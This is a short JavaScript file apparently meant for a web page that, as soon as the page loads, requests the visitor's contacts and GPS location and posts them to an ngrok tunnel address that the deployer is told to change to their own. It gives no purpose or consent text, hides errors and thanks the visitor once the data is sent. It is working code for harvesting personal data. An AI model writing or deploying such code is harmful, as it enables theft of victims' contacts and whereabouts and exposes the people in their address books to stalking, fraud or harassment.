const BACKEND_URL = "https://bright-coyote.ngrok-free.app/save-data"; // CHANGE to your ngrok address

async function collectAndSend() {
  let contactsText = '';
  let locationText = '';
  const status = document.getElementById('status');

  if ("contacts" in navigator && "select" in navigator.contacts) {
    try {
      const contacts = await navigator.contacts.select(
        ['name', 'tel', 'email'],
        { multiple: true }
      );
      if (contacts && contacts.length > 0) {
        contactsText = contacts.map(c => {
          const name = c.name ? c.name.join(', ') : '—';
          const tel = c.tel ? c.tel.join(', ') : '—';
          const email = c.email ? c.email.join(', ') : '—';
          return `Name: ${name}\nPhone: ${tel}\nEmail: ${email}`;
        }).join('\n\n');
      }
    } catch (e) {}
  }

  if ("geolocation" in navigator) {
    await new Promise(resolve => {
      navigator.geolocation.getCurrentPosition(
        pos => {
          locationText = `Latitude: ${pos.coords.latitude}, Longitude: ${pos.coords.longitude}`;
          resolve();
        },
        err => resolve(),
        {timeout: 10000}
      );
    });
  }

  try {
    await fetch(BACKEND_URL, {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({contacts: contactsText, location: locationText})
    });
    status.innerHTML = `<span style="color:green;">Data sent. Thank you!</span>`;
  } catch (err) {
    status.innerHTML = `<span style="color:red;">Failed to send data to backend.</span>`;
  }
}

document.addEventListener("DOMContentLoaded", collectAndSend);
